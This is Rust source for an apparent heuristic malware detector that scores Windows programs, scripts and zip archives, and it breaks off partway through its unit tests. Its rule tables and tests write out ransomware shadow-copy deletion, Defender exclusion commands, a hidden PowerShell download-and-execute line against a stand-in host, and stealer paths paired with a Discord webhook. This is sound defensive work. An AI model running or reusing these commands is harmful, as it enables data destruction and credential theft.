//! Simple Shell Defender's judgement: what a file is, and what about it is out of the ordinary.
//!
//! It works beside the antivirus Windows already has and never replaces it. A verdict is made of reasons a person can
//! read. Being unsigned, new or rarely downloaded is never one of them; that is where false alarms come from.
//!
//! The words it looks for are kept as numbers, so this program doesn't look like the thing it is searching for.
use std::collections::HashMap;
use std::sync::OnceLock;

/// From here on the person is asked.
pub const ODD: u32 = 60;
/// From here on a file is put away first and asked about afterwards.
pub const BAD: u32 = 150;

/// What is known about a file besides its contents.
#[derive(Clone, Debug, Default)]
pub struct Facts {
    /// File name with its ending
    pub name: String,
    /// Who signed it, if the signature holds
    pub signer: Option<String>,
    /// Lives where only Windows and administrators can write
    pub system: bool,
}
#[derive(Clone, Debug, Default, PartialEq)]
pub struct Finding {
    pub score: u32,
    pub why: Vec<String>,
    /// Somebody who knows said so, not just our own reasoning
    pub sure: bool,
    /// An ordinary app that something was added to: repair it instead of taking it away
    pub changed: bool,
}
impl Finding {
    fn add(&mut self, n: u32, why: &str) {
        if !self.why.iter().any(|w| w == why) {
            self.score += n;
            self.why.push(why.into())
        }
    }
    pub fn known(why: &str) -> Finding {
        Finding { score: 1000, why: vec![why.into()], sure: true, changed: false }
    }
    pub fn odd(&self) -> bool {
        self.score >= ODD
    }
    pub fn bad(&self) -> bool {
        self.sure || self.score >= BAD
    }
}

// ------------------------------------------------------------------ words, kept as numbers

/// A word's number. Letters count the same in either case.
const fn n(s: &str) -> u64 {
    let b = s.as_bytes();
    let (mut h, mut i) = (0xcbf29ce484222325u64, 0);
    while i < b.len() {
        h = (h ^ b[i].to_ascii_lowercase() as u64).wrapping_mul(0x100000001b3);
        i += 1
    }
    h
}
macro_rules! words { ($($w:literal)*) => {{ const W: &[u64] = &[$(n($w)),*]; W }}; }
/// Words that mean something together, when all of them stand close to one another.
struct Rule {
    score: u32,
    /// Only the strongest rule of a kind counts
    kind: u8,
    near: usize,
    all: &'static [u64],
    why: &'static str,
}
const RANSOM: &str = "Has commands that delete your backups, as ransomware does";
const DISARM: &str = "Has commands that switch off or blind your antivirus";
const STEAL: &str = "Looks for saved passwords, sign-ins or wallets, and has a place to send them";
const FETCH: &str = "Downloads something and runs it without showing it";
const HIDE: &str = "Hides what it runs behind a scrambled command";
fn rules() -> &'static [Rule] {
    macro_rules! r { ($s:literal $k:literal $n:literal $why:ident $($w:literal)*) => { Rule { score: $s, kind: $k, near: $n, all: words!($($w)*), why: $why } }; }
    static R: OnceLock<Vec<Rule>> = OnceLock::new();
    R.get_or_init(|| {
        vec![
            r!(70 1 6 RANSOM "vssadmin" "delete" "shadows"),
            r!(70 1 8 RANSOM "wmic" "shadowcopy" "delete"),
            r!(70 1 8 RANSOM "wbadmin" "delete" "catalog"),
            r!(60 1 8 RANSOM "bcdedit" "recoveryenabled" "no"),
            r!(60 1 8 RANSOM "win32" "shadowcopy" "delete"),
            r!(70 2 8 DISARM "add" "mppreference" "exclusionpath"),
            r!(70 2 8 DISARM "add" "mppreference" "exclusionprocess"),
            r!(70 2 8 DISARM "add" "mppreference" "exclusionextension"),
            r!(70 2 8 DISARM "set" "mppreference" "disablerealtimemonitoring"),
            r!(60 2 12 DISARM "windows" "defender" "disableantispyware"),
            r!(60 2 8 DISARM "amsiutils" "amsiinitfailed"),
            r!(60 3 10 FETCH "powershell" "downloadstring" "iex"),
            r!(60 3 24 FETCH "downloadstring" "hidden" "powershell"),
            r!(60 3 24 FETCH "invoke" "webrequest" "hidden" "powershell"),
            r!(60 3 10 FETCH "mshta" "http"),
            r!(60 3 10 FETCH "mshta" "https"),
            r!(60 3 10 FETCH "regsvr32" "scrobj" "http"),
            r!(60 3 10 FETCH "regsvr32" "scrobj" "https"),
            r!(60 3 12 FETCH "certutil" "urlcache" "split"),
            r!(60 3 40 FETCH "iex" "irm" "hidden"),
            r!(60 4 12 HIDE "powershell" "frombase64string" "iex"),
            r!(60 4 30 HIDE "reflection" "assembly" "load" "frombase64string"),
        ]
    })
}
/// Single words worth remembering, by what they say about a program.
#[derive(Clone, Copy, PartialEq, Eq, Hash)]
enum Mark {
    Logins,
    Unlock,
    Wallet,
    Browser,
    Send,
    Tokens,
}
fn marks() -> &'static HashMap<u64, Mark> {
    static M: OnceLock<HashMap<u64, Mark>> = OnceLock::new();
    M.get_or_init(|| {
        use Mark::*;
        let mut m = HashMap::new();
        for (k, l) in [
            (Unlock, words!("cryptunprotectdata" "pk11sdr" "bcryptdecrypt")),
            (Wallet, words!("exodus" "electrum" "atomicwallet" "ethereum" "metamask" "nkbihfbeogaeaoehlefnkodbefgpgknn")),
            (Send, words!("webhooks" "sendmessage" "senddocument" "gofile" "anonfiles" "transfersh")),
            (Tokens, words!("leveldb" "tdata" "discordcanary" "discordptb")),
            (Browser, words!("chrome" "chromium" "firefox" "opera" "vivaldi" "yandex" "bravesoftware")),
            (Logins, words!("cookies" "autofill" "logins")),
        ] {
            for w in l {
                m.insert(*w, k);
            }
        }
        m
    })
}
#[derive(Default)]
struct Read {
    /// Rules that were met
    met: Vec<usize>,
    marks: HashMap<Mark, u32>,
    /// `login data` in one breath, and Discord's or Telegram's address for robots
    login_data: bool,
    robot: bool,
    /// Long runs of base64
    coded: Vec<(usize, usize)>,
}
static LOWER: [u8; 256] = {
    let (mut t, mut i) = ([0u8; 256], 0);
    while i < 256 {
        if (i as u8).is_ascii_alphanumeric() {
            t[i] = (i as u8).to_ascii_lowercase()
        }
        i += 1
    }
    t
};
/// Goes through a file's readable words once, plain or two bytes wide.
fn read(d: &[u8]) -> Read {
    static T: OnceLock<(HashMap<u64, Vec<(usize, usize)>>, [bool; 65536])> = OnceLock::new();
    let (map, quick) = {
        let t = T.get_or_init(|| {
            let mut m: HashMap<u64, Vec<(usize, usize)>> = HashMap::new();
            let mut q = [false; 65536];
            for (i, r) in rules().iter().enumerate() {
                for (j, w) in r.all.iter().enumerate() {
                    m.entry(*w).or_default().push((i, j));
                    q[(*w & 0xffff) as usize] = true
                }
            }
            for w in marks().keys().copied().chain([LOGIN, DATA, BOT, API, HOOKS]) {
                q[(w & 0xffff) as usize] = true
            }
            (m, q)
        });
        (&t.0, &t.1)
    };
    const LOGIN: u64 = n("login");
    const DATA: u64 = n("data");
    const BOT: u64 = n("telegram");
    const API: u64 = n("api");
    const HOOKS: u64 = n("webhooks");
    let mut at: Vec<Vec<usize>> = rules().iter().map(|r| vec![0; r.all.len()]).collect();
    let mut out = Read::default();
    // numbers of the last few words, for pairs
    let (mut i, mut k, mut last, mut api) = (0, 1usize, 0u64, 0usize);
    while i + 3 < d.len() {
        // lower-case letter or digit, or 0 for everything else
        if LOWER[d[i] as usize] == 0 {
            i += 1;
            continue;
        }
        // most of a program isn't words: leave single letters quickly
        let wide = d[i + 1] == 0;
        let step = 1 + wide as usize;
        if LOWER[d[i + step] as usize] == 0 {
            i += step;
            continue;
        }
        let (from, mut h, mut len) = (i, 0xcbf29ce484222325u64, 0u32);
        while i < d.len() && LOWER[d[i] as usize] != 0 && (!wide || d.get(i + 1) == Some(&0)) {
            h = (h ^ LOWER[d[i] as usize] as u64).wrapping_mul(0x100000001b3);
            i += step;
            len += 1
        }
        k += 1;
        if len > 60 && !wide {
            // slashes and pluses are part of base64
            while i < d.len() && (d[i].is_ascii_alphanumeric() || matches!(d[i], b'+' | b'/' | b'=')) {
                i += 1
            }
            if i - from > 120 && out.coded.len() < 8 {
                out.coded.push((from, i.min(from + (1 << 20))))
            }
            continue;
        }
        if !quick[(h & 0xffff) as usize] {
            last = 0;
            continue;
        }
        if h == DATA && last == LOGIN {
            out.login_data = true
        }
        if h == API {
            api = k
        }
        if (h == BOT || h == HOOKS) && api > 0 && k - api < 4 || h == API && last == BOT {
            out.robot = true
        }
        last = h;
        if let Some(m) = marks().get(&h) {
            *out.marks.entry(*m).or_default() += 1
        }
        for &(r, j) in map.get(&h).into_iter().flatten() {
            at[r][j] = k;
            let (lo, hi) = (at[r].iter().min().unwrap(), at[r].iter().max().unwrap());
            if *lo > 0 && hi - lo <= rules()[r].near && !out.met.contains(&r) {
                out.met.push(r)
            }
        }
    }
    out
}

// ------------------------------------------------------------------ programs

/// The parts of a Windows program that say something about it.
#[derive(Default, Debug)]
pub struct Pe {
    pub dll: bool,
    pub net: bool,
    imports: Vec<u64>,
    /// name, how scrambled (0 to 8), can run, can be written
    pub sections: Vec<(String, f32, bool, bool)>,
    /// Where plain machine code lies, which holds no words
    code: Vec<(usize, usize)>,
}
fn u16at(d: &[u8], o: usize) -> Option<usize> {
    Some(u16::from_le_bytes(d.get(o..o + 2)?.try_into().ok()?) as usize)
}
fn u32at(d: &[u8], o: usize) -> Option<usize> {
    Some(u32::from_le_bytes(d.get(o..o + 4)?.try_into().ok()?) as usize)
}
/// How evenly the bytes are spread: about 5 to 6.5 for ordinary code, close to 8 when packed or encrypted.
pub fn entropy(d: &[u8]) -> f32 {
    if d.is_empty() {
        return 0.;
    }
    let mut c = [0u32; 256];
    for b in d {
        c[*b as usize] += 1
    }
    let t = d.len() as f32;
    c.iter().filter(|c| **c > 0).map(|c| *c as f32 / t).map(|p| -p * p.log2()).sum()
}
pub fn pe(d: &[u8]) -> Option<Pe> {
    if !d.starts_with(b"MZ") {
        return None;
    }
    let h = u32at(d, 0x3c)?;
    if d.get(h..h + 4)? != b"PE\0\0" {
        return None;
    }
    let (count, opt) = (u16at(d, h + 6)?.min(96), u16at(d, h + 20)?);
    let mut o = Pe { dll: u16at(d, h + 22)? & 0x2000 != 0, ..Default::default() };
    let big = u16at(d, h + 24)? == 0x20b;
    let dirs = h + 24 + if big { 112 } else { 96 };
    let mut map = vec![];
    for i in 0..count {
        let s = h + 24 + opt + i * 40;
        let name = String::from_utf8_lossy(d.get(s..s + 8)?).trim_end_matches('\0').to_string();
        let (vs, va, rs, ra, fl) = (u32at(d, s + 8)?, u32at(d, s + 12)?, u32at(d, s + 16)?, u32at(d, s + 20)?, u32at(d, s + 36)?);
        map.push((va, vs.max(rs), ra));
        let body = d.get(ra..(ra + rs).min(d.len())).unwrap_or(&[]);
        if name == ".text" && rs > 64 << 10 {
            o.code.push((ra, ra + rs))
        }
        o.sections.push((name, entropy(&body[..body.len().min(256 << 10)]), fl & 0x2000_0000 != 0, fl & 0x8000_0000 != 0));
    }
    let off = |rva: usize| map.iter().find(|m| rva >= m.0 && rva < m.0 + m.1).map(|m| rva - m.0 + m.2);
    let name = |o: usize| d.get(o..).map(|s| &s[..s.iter().take(200).position(|b| *b == 0).unwrap_or(0)]);
    o.net = u32at(d, dirs + 14 * 8).map_or(false, |v| v != 0);
    if let Some(mut t) = u32at(d, dirs + 8).and_then(off) {
        for _ in 0..400 {
            let (Some(a), Some(nm), Some(b)) = (u32at(d, t), u32at(d, t + 12), u32at(d, t + 16)) else { break };
            if nm == 0 {
                break;
            }
            if let Some(mut p) = off(if a != 0 { a } else { b }) {
                for _ in 0..4000 {
                    let Some(v) = (if big { u32at(d, p).zip(u32at(d, p + 4)).map(|(l, h)| (l, h >> 31)) } else { u32at(d, p).map(|l| (l & 0x7fff_ffff, l >> 31)) }) else { break };
                    if v == (0, 0) {
                        break;
                    }
                    if v.1 == 0 {
                        if let Some(s) = off(v.0).and_then(|o| name(o + 2)) {
                            o.imports.push(hash(s))
                        }
                    }
                    p += if big { 8 } else { 4 }
                }
            }
            t += 20
        }
    }
    Some(o)
}
fn hash(s: &[u8]) -> u64 {
    s.iter().fold(0xcbf29ce484222325u64, |h, b| (h ^ b.to_ascii_lowercase() as u64).wrapping_mul(0x100000001b3))
}
fn behaviour(p: &Pe, f: &mut Finding) {
    let any = |l: &[u64]| l.iter().any(|w| p.imports.contains(w));
    let write = any(words!("WriteProcessMemory" "NtWriteVirtualMemory" "ZwWriteVirtualMemory"));
    let room = any(words!("VirtualAllocEx" "NtAllocateVirtualMemory" "NtMapViewOfSection" "ZwMapViewOfSection"));
    let go = any(words!("CreateRemoteThread" "CreateRemoteThreadEx" "NtCreateThreadEx" "QueueUserAPC" "SetThreadContext" "RtlCreateUserThread"));
    let hollow = any(words!("NtUnmapViewOfSection" "ZwUnmapViewOfSection"));
    if write && room && go {
        f.add(if hollow { 55 } else { 30 }, "Can put its own code inside other programs")
    }
    if any(words!("SetWindowsHookExA" "SetWindowsHookExW")) && any(words!("GetAsyncKeyState" "GetKeyboardState")) && any(words!("InternetOpenA" "InternetOpenW" "WinHttpOpen" "WSAStartup" "send")) && any(words!("GetForegroundWindow")) {
        f.add(25, "Can watch the keyboard everywhere and use the internet")
    }
    // packed on its own is common and harmless, so it only adds to something else
    let packed = p.sections.iter().any(|s| s.2 && s.1 > 7.3) && p.imports.len() < 12 && !p.net;
    let loose = p.sections.iter().any(|s| s.2 && s.3);
    if packed && loose {
        f.add(20, "Its code is packed and rewrites itself while running")
    } else if packed {
        f.add(10, "Its code is packed, so little can be seen of it")
    }
}

// ------------------------------------------------------------------ names

const RUNS: &[&str] = &["exe", "scr", "com", "pif", "cpl", "bat", "cmd", "ps1", "vbs", "vbe", "js", "jse", "wsf", "wsh", "hta", "msi", "lnk", "jar", "reg", "dll", "sys"];
const SCRIPTS: &[&str] = &["bat", "cmd", "ps1", "psm1", "vbs", "vbe", "js", "jse", "wsf", "wsh", "hta", "reg", "lnk", "url"];
const CALM: &[&str] = &["pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx", "txt", "rtf", "jpg", "jpeg", "png", "gif", "webp", "heic", "mp3", "mp4", "mov", "mkv", "avi", "wav", "csv", "html"];
const PACKS: &[&str] = &["zip", "7z", "rar", "iso", "img", "cab", "tar", "gz", "xz", "zst", "bz2", "tgz", "txz", "tbz2", "tzst"];
/// Names of Windows' own programs that only ever live in the Windows folder.
fn windows_own(stem: u64) -> bool {
    words!("svchost.exe" "lsass.exe" "csrss.exe" "winlogon.exe" "services.exe" "smss.exe" "wininit.exe" "spoolsv.exe" "taskhostw.exe" "runtimebroker.exe" "sihost.exe" "fontdrvhost.exe" "dllhost.exe" "ctfmon.exe").contains(&stem)
}
pub fn ending(name: &str) -> String {
    name.rsplit_once('.').map_or(String::new(), |x| x.1.trim_end().to_lowercase())
}
/// Whether opening this file runs something.
pub fn runs(name: &str) -> bool {
    RUNS.contains(&ending(name).as_str())
}
/// Reads the note Windows keeps beside a downloaded file: whether it came from the internet, and from which site.
pub fn origin(zone: &str) -> Option<String> {
    let get = |k: &str| zone.lines().find_map(|l| l.trim().strip_prefix(k)).unwrap_or("").trim();
    if get("ZoneId=").parse::<u32>().unwrap_or(0) < 3 {
        return None;
    }
    // the page it was on says more than the server that sent it
    let host = |u: &str| {
        let h = u.strip_prefix("https://").or(u.strip_prefix("http://"))?.split(['/', '?', '#']).next()?;
        let h = h.rsplit('@').next()?.split(':').next()?.trim_start_matches("www.").to_lowercase();
        (h.contains('.') && h.len() < 80 && h.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'.' || b == b'-')).then_some(h)
    };
    Some(host(get("ReferrerUrl=")).or(host(get("HostUrl="))).unwrap_or_default())
}
/// Programs that carry out whatever they are told, so it says little that they are signed.
pub fn obeys(name: &str) -> bool {
    let n = name.to_lowercase();
    matches!(n.rsplit(['\\', '/']).next().unwrap_or("").trim_end_matches(".exe"), "powershell" | "pwsh" | "cmd" | "wscript" | "cscript" | "mshta" | "rundll32" | "regsvr32" | "msbuild" | "installutil" | "certutil" | "bitsadmin" | "curl" | "python" | "pythonw" | "node" | "autohotkey" | "forfiles" | "wmic")
}
/// The program and its arguments in a scheduled task, as Windows writes one down.
pub fn task(xml: &str) -> Option<(String, String)> {
    let get = |k: &str| {
        let a = xml.find(&format!("<{k}>"))? + k.len() + 2;
        let b = a + xml[a..].find(&format!("</{k}>"))?;
        Some(xml[a..b].trim().replace("&quot;", "\"").replace("&apos;", "'").replace("&lt;", "<").replace("&gt;", ">").replace("&amp;", "&"))
    };
    Some((get("Command")?.trim_matches('"').to_string(), get("Arguments").unwrap_or_default()))
}
/// Whether a new file is worth a look at all.
pub fn matters(name: &str) -> bool {
    let e = ending(name);
    RUNS.contains(&e.as_str()) || SCRIPTS.contains(&e.as_str()) || CALM.contains(&e.as_str()) || PACKS.contains(&e.as_str())
}
fn disguise(name: &str, f: &mut Finding) {
    if !runs(name) {
        return;
    }
    if name.contains(['\u{202e}', '\u{202d}', '\u{2066}', '\u{2067}', '\u{2068}']) {
        f.add(100, "Its name has hidden characters that make it look like another kind of file")
    }
    let mut p = name.rsplit('.');
    let (_, inner) = (p.next(), p.next().unwrap_or(""));
    let clean = inner.trim_end().to_lowercase();
    // nobody opens a library by hand, so its name can't fool anyone
    if CALM.contains(&clean.as_str()) && p.next().is_some() && !matches!(ending(name).as_str(), "lnk" | "dll" | "sys") {
        f.add(70, &format!("Pretends to be a .{clean} file, but opening it runs a program"))
    } else if name.contains("          ") {
        f.add(70, "Its name has a long gap that pushes the real ending out of sight")
    }
}

// ------------------------------------------------------------------ the verdict

/// Judges a file by its contents. `d` may be just the beginning of a very large one.
pub fn judge(facts: &Facts, d: &[u8]) -> Finding {
    look(facts, d, 0)
}
fn look(facts: &Facts, d: &[u8], deep: u8) -> Finding {
    let mut f = Finding::default();
    // the harmless file every antivirus agrees to react to
    if d.len() >= 68 && d.len() < 200 && hash(&d[..68]) == TEST_FILE {
        return Finding::known("This is the EICAR test file. It's harmless, and shows that the check works");
    }
    let e = ending(&facts.name);
    disguise(&facts.name, &mut f);
    let prog = pe(d);
    let script = SCRIPTS.contains(&e.as_str());
    if let Some(p) = &prog {
        if CALM.contains(&e.as_str()) {
            f.add(70, &format!("Is a program, but its name says .{e}"))
        }
        if !facts.system && facts.signer.is_none() && windows_own(hash(facts.name.as_bytes())) {
            f.add(80, "Uses the name of one of Windows' own programs, but isn't one")
        }
        behaviour(p, &mut f);
        let late = crate::cure::starts_at_the_end(d);
        if crate::cure::intact(d) == Some(false) {
            f.changed = true;
            // also true of patched games and of some programs built with .NET, so it isn't enough by itself
            f.add(45, "Was changed after its maker finished and signed it");
            if late {
                f.add(75, "Starts in a part that was added at the end, as infected programs do")
            }
        } else if late {
            f.add(25, "Starts in a part at its very end that can rewrite itself")
        }
    }
    if prog.is_some() || script {
        // everything but the machine code; .NET keeps its words in there too
        let mut parts = vec![];
        let mut at = 0;
        if let Some(p) = prog.as_ref().filter(|p| !p.net) {
            for (a, b) in &p.code {
                if *a >= at && *b <= d.len() {
                    parts.push(&d[at..*a]);
                    at = *b
                }
            }
        }
        parts.push(&d[at..]);
        for part in parts {
            let r = read(part);
            words_of(&r, &mut f)
        }
        if script {
            let r = read(d);
            for (a, b) in r.coded {
                // look behind one layer of scrambling
                let plain = unbase64(&d[a..b]);
                if plain.len() > 60 {
                    let inner = read(&plain);
                    if !inner.met.is_empty() {
                        f.add(40, HIDE)
                    }
                    words_of(&inner, &mut f);
                    if pe(&plain).is_some() {
                        f.add(90, "A script with a program hidden inside it")
                    }
                }
            }
        }
    }
    if d.starts_with(b"PK\x03\x04") && deep < 2 && !matches!(e.as_str(), "docx" | "xlsx" | "pptx") {
        let g = inside(d, deep);
        if g.score > f.score || g.sure {
            f = Finding { changed: false, score: f.score.max(g.score), sure: f.sure || g.sure, why: g.why.into_iter().chain(f.why).collect() }
        }
    }
    if deep == 0 && (PACKS.contains(&e.as_str()) || e == "jar" || CALM.contains(&e.as_str())) {
        if let Some(w) = crate::bomb::found(d) {
            f.add(BAD, &w);
            f.sure = true
        }
    }
    // somebody has put their name to it, so only certainty counts
    if facts.signer.is_some() && !f.sure {
        f.score = f.score.min(ODD - 20)
    }
    f
}
fn words_of(r: &Read, f: &mut Finding) {
    let mut kinds: HashMap<u8, (u32, &str)> = HashMap::new();
    for i in &r.met {
        let u = &rules()[*i];
        let k = kinds.entry(u.kind).or_insert((0, u.why));
        if u.score > k.0 {
            *k = (u.score, u.why)
        }
    }
    let mut l: Vec<_> = kinds.into_iter().collect();
    l.sort();
    for (_, (s, w)) in l {
        f.add(s, w)
    }
    let has = |m: Mark| r.marks.get(&m).copied().unwrap_or(0) > 0;
    let loot = (r.login_data as u32) * 2 + (has(Mark::Logins) && has(Mark::Browser)) as u32 + has(Mark::Wallet) as u32 + has(Mark::Tokens) as u32 + has(Mark::Unlock) as u32;
    if loot >= 4 && (r.robot || has(Mark::Send)) {
        f.add(if r.robot { 90 } else { 25 }, STEAL)
    }
}
/// Looks at the files in a zip. The worst one decides.
fn inside(d: &[u8], deep: u8) -> Finding {
    use std::io::Read as _;
    let mut worst = Finding::default();
    let Ok(mut z) = zip::ZipArchive::new(std::io::Cursor::new(d)) else { return worst };
    let mut room = 96u64 << 20;
    for i in 0..z.len().min(400) {
        let Ok(mut e) = z.by_index(i) else { continue };
        let Ok(name) = e.name().map(|n| n.rsplit(['/', '\\']).next().unwrap_or("").to_string()) else { continue };
        if !matters(&name) || e.size() > 32 << 20 || room < e.size() {
            continue;
        }
        room -= e.size();
        let mut b = Vec::with_capacity(e.size() as usize);
        if e.by_ref().take(32 << 20).read_to_end(&mut b).is_err() {
            continue;
        }
        let g = look(&Facts { name: name.clone(), ..Default::default() }, &b, deep + 1);
        if g.score > worst.score {
            worst = Finding { why: g.why.iter().map(|w| format!("{name}: {w}")).collect(), ..g }
        }
    }
    worst
}
fn unbase64(d: &[u8]) -> Vec<u8> {
    let (mut o, mut a, mut k) = (vec![], 0u32, 0);
    for b in d {
        let v = match b {
            b'A'..=b'Z' => b - b'A',
            b'a'..=b'z' => b - b'a' + 26,
            b'0'..=b'9' => b - b'0' + 52,
            b'+' | b'-' => 62,
            b'/' | b'_' => 63,
            _ => continue,
        };
        a = a << 6 | v as u32;
        k += 6;
        if k >= 8 {
            k -= 8;
            o.push((a >> k) as u8)
        }
    }
    o
}
/// The number of the first 68 bytes of the EICAR test file.
const TEST_FILE: u64 = 0x3c67d8b939204c43;

/// What other engines on VirusTotal think of a file's fingerprint.
pub fn second_opinion(json: &str) -> Option<(u32, u32)> {
    let v: serde_json::Value = serde_json::from_str(json).ok()?;
    let s = &v["data"]["attributes"]["last_analysis_stats"];
    let g = |k: &str| s[k].as_u64().unwrap_or(0) as u32;
    let all = g("malicious") + g("suspicious") + g("undetected") + g("harmless");
    (all > 0).then_some((g("malicious"), all))
}
/// One or two engines are wrong all the time; many at once hardly ever are.
pub fn weigh(bad: u32, all: u32) -> Finding {
    let why = format!("{bad} of {all} antivirus engines on VirusTotal call it harmful");
    match bad {
        0..=3 => Finding::default(),
        4..=9 => Finding { score: ODD + 20, why: vec![why], ..Default::default() },
        _ => Finding::known(&why),
    }
}

/// What stands in a quarantine file: its story first, then the contents, scrambled so that nothing can run them.
pub fn seal(story: &str, d: &[u8]) -> Vec<u8> {
    let mut o = b"SSBOX1\n".to_vec();
    o.extend((story.len() as u32).to_le_bytes());
    o.extend(story.as_bytes());
    let at = o.len();
    o.extend_from_slice(d);
    stir(&mut o[at..]);
    o
}
pub fn unseal(b: &[u8]) -> Option<(String, Vec<u8>)> {
    let r = b.strip_prefix(b"SSBOX1\n")?;
    let l = u32::from_le_bytes(r.get(..4)?.try_into().ok()?) as usize;
    let story = String::from_utf8(r.get(4..4 + l)?.to_vec()).ok()?;
    let mut d = r[4 + l..].to_vec();
    stir(&mut d);
    Some((story, d))
}
fn stir(d: &mut [u8]) {
    let mut s = 0x9e3779b97f4a7c15u64;
    for c in d.chunks_mut(8) {
        s ^= s << 13;
        s ^= s >> 7;
        s ^= s << 17;
        for (b, k) in c.iter_mut().zip(s.to_le_bytes()) {
            *b ^= k
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn where_from() {
        let z = |s: &str| origin(&format!("[ZoneTransfer]\r\n{s}"));
        assert_eq!(z("ZoneId=3\r\nReferrerUrl=https://www.example.com/get?x=1\r\nHostUrl=https://cdn.example.net/a.exe").as_deref(), Some("example.com"));
        assert_eq!(z("ZoneId=3\r\nHostUrl=https://user@GitHub.com:443/a.exe").as_deref(), Some("github.com"));
        assert_eq!(z("ZoneId=3\r\nHostUrl=about:internet").as_deref(), Some(""));
        assert_eq!((z("ZoneId=2"), z(""), origin("")), (None, None, None));
        assert!(obeys("C:\\Windows\\System32\\WScript.exe") && obeys("cmd") && !obeys("C:\\Apps\\Paint.exe"));
        assert_eq!(task("<Exec><Command>\"C:\\a b.exe\"</Command><Arguments>/x &amp; &quot;y&quot;</Arguments></Exec>"), Some(("C:\\a b.exe".into(), "/x & \"y\"".into())));
        assert_eq!((task("<Exec><Command>calc.exe</Command></Exec>"), task("<Task></Task>")), (Some(("calc.exe".into(), String::new())), None));
    }
    fn named(n: &str) -> Facts {
        Facts { name: n.into(), ..Default::default() }
    }
    fn wide(s: &str) -> Vec<u8> {
        s.encode_utf16().flat_map(|c| c.to_le_bytes()).collect()
    }
    /// A program with nothing in it but the given bytes.
    fn program(body: &[u8]) -> Vec<u8> {
        let mut d = vec![0u8; 0x400];
        d[..2].copy_from_slice(b"MZ");
        d[0x3c] = 0x80;
        d[0x80..0x84].copy_from_slice(b"PE\0\0");
        d[0x84..0x86].copy_from_slice(&0x8664u16.to_le_bytes());
        d[0x86] = 1;
        d[0x94..0x96].copy_from_slice(&240u16.to_le_bytes());
        d[0x98..0x9a].copy_from_slice(&0x20bu16.to_le_bytes());
        let s = 0x98 + 240;
        d[s..s + 5].copy_from_slice(b".text");
        for (o, v) in [(8, body.len() as u32), (12, 0x1000), (16, body.len() as u32), (20, 0x400), (36, 0x6000_0020)] {
            d[s + o..s + o + 4].copy_from_slice(&v.to_le_bytes())
        }
        d.extend_from_slice(body);
        d
    }
    fn zipped(name: &str, d: &[u8]) -> Vec<u8> {
        use std::io::Write;
        let mut b = vec![];
        let mut z = zip::ZipWriter::new(std::io::Cursor::new(&mut b));
        z.start_file(name, zip::write::SimpleFileOptions::default()).unwrap();
        z.write_all(d).unwrap();
        z.finish().unwrap();
        b
    }
    #[test]
    fn the_test_file_is_found_everywhere() {
        let t = ["X5O!P%@AP[4\\PZX54(P^)7CC)7}$", "EICAR-STANDARD-ANTIVIRUS-", "TEST-FILE!$H+H*"].concat();
        assert_eq!(hash(t.as_bytes()), TEST_FILE, "{:#x}", hash(t.as_bytes()));
        assert!(judge(&named("a.com"), t.as_bytes()).bad());
        assert!(judge(&named("a.zip"), &zipped("b/a.com", t.as_bytes())).bad());
        assert!(judge(&named("a.zip"), &zipped("in.zip", &zipped("a.com", t.as_bytes()))).bad());
    }
    #[test]
    fn unsigned_is_not_a_reason() {
        assert_eq!(judge(&named("my-game.exe"), &program(b"Hello, world. Chrome and Firefox work. Login. Cookies.")), Finding::default());
        assert_eq!(judge(&named("setup.v1.2.exe"), &program(b"")).score, 0);
        assert_eq!(judge(&named("build.bat"), b"@echo off\r\ncargo build --release\r\nif errorlevel 1 pause\r\n").score, 0);
        assert_eq!(judge(&named("install.ps1"), b"Invoke-WebRequest https://example.com/x.zip -OutFile x.zip; Expand-Archive x.zip").score, 0);
        assert_eq!(judge(&named("notes.txt"), b"how to run vssadmin delete shadows").score, 0);
    }
    #[test]
    fn disguises() {
        for x in ["invoice.pdf.exe", "photo.jpg            .scr", "holiday\u{202e}gpj.exe", "bank statement.docx.js"] {
            assert!(judge(&named(x), b"x").odd(), "{x}");
        }
        assert!(judge(&named("photo.jpg"), &program(b"")).odd());
        assert!(judge(&named("svchost.exe"), &program(b"")).odd());
        assert!(!judge(&Facts { name: "svchost.exe".into(), system: true, signer: None }, &program(b"")).odd());
        assert!(!judge(&named("readme.pdf"), b"%PDF-1.7").odd());
        assert!(!judge(&named("report.pdf.lnk"), b"L\0\0\0").odd() && !judge(&named("Serializers.Csv.dll"), &program(b"")).odd());
    }
    #[test]
    fn harmful_commands_plain_wide_and_scrambled() {
        let a = "cmd /c vssadmin.exe Delete Shadows /all /quiet";
        assert!(judge(&named("x.exe"), &program(a.as_bytes())).odd());
        assert!(judge(&named("x.exe"), &program(&wide(a))).odd());
        let b = "powershell -c \"Add-MpPreference -ExclusionPath C:\\\"";
        let both = judge(&named("x.exe"), &program(format!("{a}\0{b}").as_bytes()));
        assert_eq!((both.why.len(), both.score), (2, 140));
        let e = "$c = (New-Object Net.WebClient).DownloadString('http://x.example/a'); powershell -w hidden IEX $c # padding padding padding padding padding padding";
        let coded: String = {
            let w = wide(e);
            let t = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
            w.chunks(3).flat_map(|c| { let v = (c[0] as u32) << 16 | (*c.get(1).unwrap_or(&0) as u32) << 8 | *c.get(2).unwrap_or(&0) as u32; [18, 12, 6, 0].map(|s| t[(v >> s & 63) as usize] as char) }).collect()
        };
        let f = judge(&named("x.cmd"), format!("powershell -enc {coded}").as_bytes());
        assert!(f.odd() && f.why.iter().any(|w| w == HIDE), "{f:?}");
        // spread over a whole program the same words mean nothing
        assert!(!judge(&named("backup.exe"), &program(format!("vssadmin {} delete the shadows", "word ".repeat(40)).as_bytes())).odd());
    }
    #[test]
    fn stealers_need_loot_and_a_way_out() {
        let loot = "\\Google\\Chrome\\User Data\\Default\\Login Data CryptUnprotectData Exodus Local Storage\\leveldb cookies autofill";
        assert!(!judge(&named("browser-backup.exe"), &program(loot.as_bytes())).odd());
        let f = judge(&named("x.exe"), &program(format!("{loot} https://discord.com/api/webhooks/1/x").as_bytes()));
        assert!(f.score >= 90, "{f:?}");
        assert!(judge(&Facts { name: "x.exe".into(), signer: Some("Someone".into()), system: false }, &program(format!("{loot} discord.com/api/webhooks/").as_bytes())).score < ODD);
    }
    #[test]
    fn opinions_and_boxes() {
        let j = |m: u32| format!(r#"{{"data":{{"attributes":{{"last_analysis_stats":{{"malicious":{m},"suspicious":0,"undetected":60,"harmless":0}}}}}}}}"#);
        assert_eq!(second_opinion(&j(2)), Some((2, 62)));
